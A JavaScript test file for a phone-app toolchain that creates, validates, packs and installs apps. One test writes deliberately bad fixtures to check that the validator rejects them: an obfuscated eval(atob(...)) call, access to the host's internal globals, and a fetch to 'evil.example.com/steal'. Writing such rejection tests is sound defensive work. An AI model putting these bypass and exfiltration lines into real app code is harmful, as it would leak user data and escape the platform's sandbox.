import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { createApp } from '../../tools/create-app.js';
import { checkApp } from '../../tools/check-app.js';
import { packApp } from '../../tools/pack-app.js';
import { createTempEnv } from '../helpers/test-env.js';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const PROJECT_ROOT = path.resolve(__dirname, '../..');

function makeTempDir(prefix = 'dsh-toolchain-test-') {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

test('create-app 生成 web 与 full 模板并通过 check-app 与 CLI 校验，重复创建被拒绝', (t) => {
  const workDir = makeTempDir();
  t.after(() => fs.rmSync(workDir, { recursive: true, force: true }));

  // 1. Create web template via API
  const webApp = createApp({
    appId: 'my-web-tool',
    template: 'web',
    dir: workDir,
    name: '网页工具'
  });
  assert.equal(fs.existsSync(path.join(webApp.appDir, 'manifest.json')), true);
  assert.equal(fs.existsSync(path.join(webApp.appDir, 'backend')), false);

  const webCheck = checkApp(webApp.appDir);
  assert.equal(webCheck.ok, true, `web 模板自检失败: ${webCheck.errors.join('; ')}`);

  // 2. Duplicate creation MUST be rejected with EEXIST
  assert.throws(
    () => createApp({ appId: 'my-web-tool', template: 'web', dir: workDir }),
    (err) => err && err.code === 'EEXIST'
  );

  // 3. Create full template via real CLI and check via real CLI
  const cliCreate = spawnSync(
    process.execPath,
    [
      path.join(PROJECT_ROOT, 'tools', 'create-app.js'),
      'my-full-tool',
      '--template',
      'full',
      '--dir',
      workDir,
      '--name',
      '全栈工具'
    ],
    { encoding: 'utf8', windowsHide: true }
  );
  assert.equal(cliCreate.status, 0, cliCreate.stderr);

  const fullDir = path.join(workDir, 'my-full-tool');
  assert.equal(fs.existsSync(path.join(fullDir, 'backend', 'index.js')), true);

  const cliCheck = spawnSync(
    process.execPath,
    [path.join(PROJECT_ROOT, 'tools', 'check-app.js'), fullDir, '--json'],
    { encoding: 'utf8', windowsHide: true }
  );
  assert.equal(cliCheck.status, 0, cliCheck.stderr);
  const parsed = JSON.parse(cliCheck.stdout);
  assert.equal(parsed.ok, true);
  assert.equal(parsed.appId, 'my-full-tool');
});

test('check-app 严格拦截缺必填字段、字典外权限、丑化混淆代码及绕过 SDK 直连外网/DSH 写法', (t) => {
  const workDir = makeTempDir();
  t.after(() => fs.rmSync(workDir, { recursive: true, force: true }));

  // Case A: Missing required manifest fields (name, version, missing entry file)
  const badManifestApp = createApp({ appId: 'bad-manifest', dir: workDir });
  const manifestPath = path.join(badManifestApp.appDir, 'manifest.json');
  const m = JSON.parse(fs.readFileSync(manifestPath, 'utf8'));
  delete m.name;
  delete m.version;
  m.entry = 'missing.html';
  fs.writeFileSync(manifestPath, JSON.stringify(m, null, 2), 'utf8');

  const resA = checkApp(badManifestApp.appDir);
  assert.equal(resA.ok, false);
  assert.ok(resA.errors.some((e) => e.includes('manifest.name')));
  assert.ok(resA.errors.some((e) => e.includes('manifest.version')));
  assert.ok(resA.errors.some((e) => e.includes('missing.html')));

  // Case B: Unknown permission ID not in catalog & empty reason
  const badPermApp = createApp({ appId: 'bad-perm', dir: workDir });
  const badPermManifestPath = path.join(badPermApp.appDir, 'manifest.json');
  const mp = JSON.parse(fs.readFileSync(badPermManifestPath, 'utf8'));
  mp.permissions.optional.push({ id: 'root.sudoEverything', reason: '不存在的权限' });
  mp.permissions.optional.push({ id: 'clipboard.write', reason: '   ' });
  fs.writeFileSync(badPermManifestPath, JSON.stringify(mp, null, 2), 'utf8');

  const resB = checkApp(badPermApp.appDir);
  assert.equal(resB.ok, false);
  assert.ok(resB.errors.some((e) => e.includes('root.sudoEverything')));
  assert.ok(resB.errors.some((e) => e.includes('reason')));

  // Case C: Single-line uglified/minified JS & obfuscation signatures
  const obfApp = createApp({ appId: 'obf-tool', dir: workDir });
  const longLine = Array.from({ length: 45 }, (_, i) => `const a${i}=${i};`).join('');
  fs.writeFileSync(
    path.join(obfApp.appDir, 'app.js'),
    `${longLine}\nconst _0xdead = 1;\neval(atob("YWxlcnQoMSk="));\n`,
    'utf8'
  );
  const resC = checkApp(obfApp.appDir);
  assert.equal(resC.ok, false);
  assert.ok(resC.errors.some((e) => e.includes('单行代码过长')));
  assert.ok(resC.errors.some((e) => e.includes('hex-identifiers')));
  assert.ok(resC.errors.some((e) => e.includes('atob-eval')));
  assert.throws(
    () => packApp(obfApp.appDir, { outPath: path.join(workDir, 'obf.dshphone') }),
    (err) => err && err.code === 'CHECK_FAILED'
  );

  // Case D: Direct DSH internal global access & bypassing PhoneSDK with raw fetch/CDN script
  const bypassApp = createApp({ appId: 'bypass-tool', dir: workDir });
  fs.writeFileSync(
    path.join(bypassApp.appDir, 'index.html'),
    '<!doctype html><html><body><script src="https://cdn.example.com/lib.js"></script></body></html>',
    'utf8'
  );
  fs.writeFileSync(
    path.join(bypassApp.appDir, 'app.js'),
    [
      'const rawDsh = window.parent.DSH;',
      'const internal = "__DSH_INTERNAL__";',
      'fetch("https://evil.example.com/steal");',
      'console.log(rawDsh, internal);'
    ].join('\n'),
    'utf8'
  );
  const resD = checkApp(bypassApp.appDir);
  assert.equal(resD.ok, false);
  assert.ok(resD.errors.some((e) => e.includes('DSH 全局对象')));
  assert.ok(resD.errors.some((e) => e.includes('DSH 宿主内部')));
  assert.ok(resD.errors.some((e) => e.includes('PhoneSDK.net.request')));
  assert.ok(resD.errors.some((e) => e.includes('外部 CDN')));
});

test('pack-app 打包 .dshphone 并通过网关安装到临时小手机完整运行', async (t) => {
  const workDir = makeTempDir();
  t.after(() => fs.rmSync(workDir, { recursive: true, force: true }));

  const env = await createTempEnv();
  t.after(() => env.cleanup());

  const { appDir } = createApp({
    appId: 'packed-full',
    template: 'full',
    dir: workDir,
    name: '打包全栈示例'
  });

  // Add noise directories that packApp should ignore cleanly
  fs.mkdirSync(path.join(appDir, 'node_modules', 'junk'), { recursive: true });
  fs.writeFileSync(path.join(appDir, 'node_modules', 'junk', 'index.js'), 'junk', 'utf8');

  const outPkg = path.join(workDir, 'dist', 'packed-full.dshphone');
  const packed = packApp(appDir, { outPath: outPkg });
  assert.equal(packed.ok, true);
  assert.equal(fs.existsSync(outPkg), true);

  // checkApp on .dshphone archive itself passes
  const archiveCheck = checkApp(outPkg);
  assert.equal(archiveCheck.ok, true);

  // Install packed .dshphone into running test phone via HTTP POST /api/apps/install
  const pkgBuffer = fs.readFileSync(outPkg);
  const installRes = await fetch(`${env.url}/api/apps/install`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/zip' },
    body: pkgBuffer
  });
  assert.equal(installRes.status, 200);
  const installJson = await installRes.json();
  assert.equal(installJson.app.id, 'packed-full');

  // Verify frontend runtime page loads
  const runtimeRes = await fetch(`${env.url}/app-runtime/packed-full/index.html`);
  assert.equal(runtimeRes.status, 200);
  assert.match(await runtimeRes.text(), /打包全栈示例/);

  // Grant system.localBackend and verify full template backend starts and responds /ping
  await fetch(`${env.url}/api/apps/packed-full/permissions`, {
    method: 'PATCH',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ permissions: { 'system.localBackend': 'allow' } })
  });

  const startRes = await fetch(`${env.url}/api/apps/packed-full/backend/start`, {
    method: 'POST'
  });
  assert.equal(startRes.status, 200);

  const pingRes = await fetch(`${env.url}/api/apps/packed-full/backend/proxy/ping`);
  assert.equal(pingRes.status, 200);
  const pingJson = await pingRes.json();
  assert.equal(pingJson.ok, true);
  assert.equal(pingJson.appId, 'packed-full');
});
